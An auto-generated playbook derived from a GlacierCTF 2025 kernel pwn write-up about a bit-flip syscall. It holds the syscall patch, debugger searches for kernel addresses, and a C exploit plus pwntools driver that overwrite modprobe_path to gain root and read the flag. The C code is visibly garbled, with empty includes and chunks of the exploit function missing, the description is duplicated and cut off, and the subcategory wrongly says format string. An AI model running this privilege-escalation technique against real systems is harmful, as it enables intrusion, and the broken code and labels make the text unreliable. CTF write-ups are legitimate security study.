# flip flip hooray

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17A8D0091A1946A9`
> Repository: LosFuzzys/GlacierCTF2025_writeups
> Original path: pwn/flip-flip-hooray/solution/WRITEUP.md
> Source: https://github.com/LosFuzzys/GlacierCTF2025_writeups/blob/ee0cb9a353191591eb6ca5af1d81dcc05e15ab94/pwn/flip-flip-hooray/solution/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

https://ecomaikgolf.com/posts/0017-glacierctf2025---flipfliphooray/ Flip Flip Hooray! is a pwn challlenge I authored in GlacierCTF 2025. Some hours before the CTF end it had 18 solves. "Flip Flip Hooray!" is a very simple kernel pwn involving the technique published by Google Project Zero on a recent blogpost. We are given a latest arm64 kernel with a new additional syscall, flipper: The syscall is used to flip one single bit. That is the only modification that has been done to the kernel. Knowing the location to flips_left, a player could achieve infinite bitflips. The problem is that theoretically this should not be possible. The challence circles arround the following blogpost by project zero. I recommend first reading this blogpost before continuing reading this writeup. I could try to re-explain it but I probably cannot do it better :) (and I am beyond fried) After we know the physm

## Concept

https://ecomaikgolf.com/posts/0017-glacierctf2025---flipfliphooray/ Flip Flip Hooray! is a pwn challlenge I authored in GlacierCTF 2025. Some hours before the CTF end it had 18 solves. "Flip Flip Hooray!" is a very simple kernel pwn involving the technique published by Google Project Zero on a recent blogpost. We are given a latest arm64 kernel with a new additional syscall, flipper: The syscall is used to flip one single bit. That is the only modification that has been done to the kernel. Knowing the location to flips_left, a player could achieve infinite bitflips. The problem is that theoretically this should not be possible. The challence circles arround the following blogpost by project zero. I recommend first reading this blogpost before continuing reading this writeup. I could try to re-explain it but I probably cannot do it better :) (and I am beyond fried) After we know the physm

## Objective

Reproduce the documented solution for flip flip hooray and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
diff -Naru a/kernel/sys.c b/kernel/sys.c
--- a/kernel/sys.c	2025-11-02 14:18:05.000000000 +0100
+++ b/kernel/sys.c	2025-11-11 16:41:53.462622275 +0100
@@ -2989,3 +2989,20 @@
 	return 0;
 }
 #endif /* CONFIG_COMPAT */
+
+SYSCALL_DEFINE2(flipper, void __user *, addr, __u8, bit)
+{
+    static u64 flips_left = 0xDEADBADC0DE00001;
+
+    if (bit >= 8)
+      return -EINVAL;
+    if (flips_left <= 0xDEADBADC0DE00000)
+      return -EINVAL;
+
+    u8 *p = (u8 *)addr;
+    *p ^= (1U << bit);
+
+    flips_left -= 1;
+
+    return 0;
+}
diff -Naru a/scripts/syscall.tbl b/scripts/syscall.tbl
--- a/scripts/syscall.tbl	2025-11-02 14:18:05.000000000 +0100
+++ b/scripts/syscall.tbl	2025-11-11 16:41:54.870632757 +0100
@@ -410,3 +410,4 @@
 467	common	open_tree_attr			sys_open_tree_attr
 468	common	file_getattr			sys_file_getattr
 469	common	file_setattr			sys_file_setattr
+666	common	flipper     			sys_flipper

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
pwndbg> search -t qword 0xDEADBADC0DE00001
Searching for an 8-byte integer: b'\x01\x00\xe0\r\xdc\xba\xad\xde'
[pt_ffffff8002040] 0xffffff8002381dc0 0xdeadbadc0de00001
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
pwndbg> search -t string "/sbin/modprobe"
Searching for string: b'/sbin/modprobe\x00'
[pt_ffffff8002040] 0xffffff80023fcbc0 '/sbin/modprobe'
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define BUG()                                                                  \
  do {                                                                         \
    fprintf(stderr, "Error on %s:%d\n", __FILE__, __LINE__);                   \
    abort();                                                                   \
  } while (0)
#define unlikely(x) __builtin_expect(!!(x), 0)
#define BUG_ON(condition)                                                      \
  do {                                                                         \
    if (unlikely(condition))                                                   \
      BUG();                                                                   \
  } while (0)

#ifndef __NR_flipper
#define __NR_flipper 666
#endif

#define FLIPS_LEFT_ADDR      0xffffff8002381dc0
#define MODPROBE_PATH_ADDR   0xffffff80023fcbc0
#define MODPROBE_PATH        "/sbin/modprobe"
#define EXPLOIT_PATH         "/tmp/a\00"

void flip(uintptr_t opt_addr, unsigned char bit) {
    unsigned char *target_ptr = (unsigned char *)(uintptr_t)opt_addr;
    printf("  flipper(%p,%d)\n", target_ptr, bit);
    BUG_ON(syscall(__NR_flipper, (void*)target_ptr, (unsigned char)bit)  /tmp/a");
    system("chmod +x /tmp/a");

    printf("[+] Obtaining infinite bitflips at %p\n", (void *)FLIPS_LEFT_ADDR);
    flip(FLIPS_LEFT_ADDR + 7, 0);

    printf("[+] Overwriting modprobe with /tmp/a at %p\n", (void *)MODPROBE_PATH_ADDR);
    size_t l = strlen(EXPLOIT_PATH) + 1;
    for(size_t i = 0; i > j) & 0b1)
                flip(MODPROBE_PATH_ADDR + i, j);
        }
    }

    // Funnily enough while debugging I noticed this caused modprobe_path to run, so I take it
    printf("[*] Forcing modprobe to be loaded\n");
    printf("  yes | ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null user@127.0.0.1 -p 22 &>/dev/null\n");
    system("yes | ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null user@127.0.0.1 -p 22 &>/dev/null");

    printf("[*] Reading /tmp/flag.txt\n  ");
    system("cat /tmp/flag.txt");
}

int main(int argc, char **argv) {
    setvbuf(stdin,  NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    exploit();
    return 0;
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
tempdir = tempfile.TemporaryDirectory()
port_instance = None
def parse_and_get_ssh(i):
    global port_instance
    i.sendlineafter(b"Press [ENTER] to start the instance", b"")

    i.recvuntil(b"<REDACTED_PRIVATE_KEY>").decode()

    log.success(f"Got the key to connect:\n{key}")

    i.recvuntil(b"Connect with 'ssh -p")
    port_instance = i.recvline().decode().split()[0]

    # probably can be simplified with privkey as str on ssh()
    with open(f'{tempdir.name}/key', 'w') as f:
        f.write(key)
        f.write('\n')
    os.chmod(f"{tempdir.name}/key", 0o600)

    # This is helpful to debug manually via ssh
    log.success(f"Got the connection info: ssh -p{port_instance}" \
        f" -i {tempdir.name}/key user@{host}")

    s = None
    while s == None or not s.connected():
        try:
            s = ssh(timeout=5,
                    user='user',
                    host=host,
                    port=int(port_instance),
                    keyfile=f'{tempdir.name}/key',
                    ignore_config=True
            )
        except Exception:
            s = None

        if s == None or not s.connected():
            log.info("Challenge not ready yet, waiting...")
            sleep(5)

    return s

io = start()

pass_pow(io)
s  = parse_and_get_ssh(io)

s.upload(b"./exploit-c", b"/tmp/exploit")
sh = s.shell('/bin/sh')

sh.sendlineafter(b"$", b"chmod +x /tmp/exploit")
sh.sendlineafter(b"$", b"/tmp/exploit")

log.info("Waiting 5 seconds...")
f = find_flag(sh.recvrepeat(5))
sh.close()
s.close()
if f is not None:
    log.success(f)
    exit(0)
else:
    # Remember to return nonzero if something failed
    exit(1)
```

## Source

- Repository: `LosFuzzys/GlacierCTF2025_writeups`
- Path: `pwn/flip-flip-hooray/solution/WRITEUP.md`
- Commit: `ee0cb9a353191591eb6ca5af1d81dcc05e15ab94`
- URL: https://github.com/LosFuzzys/GlacierCTF2025_writeups/blob/ee0cb9a353191591eb6ca5af1d81dcc05e15ab94/pwn/flip-flip-hooray/solution/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
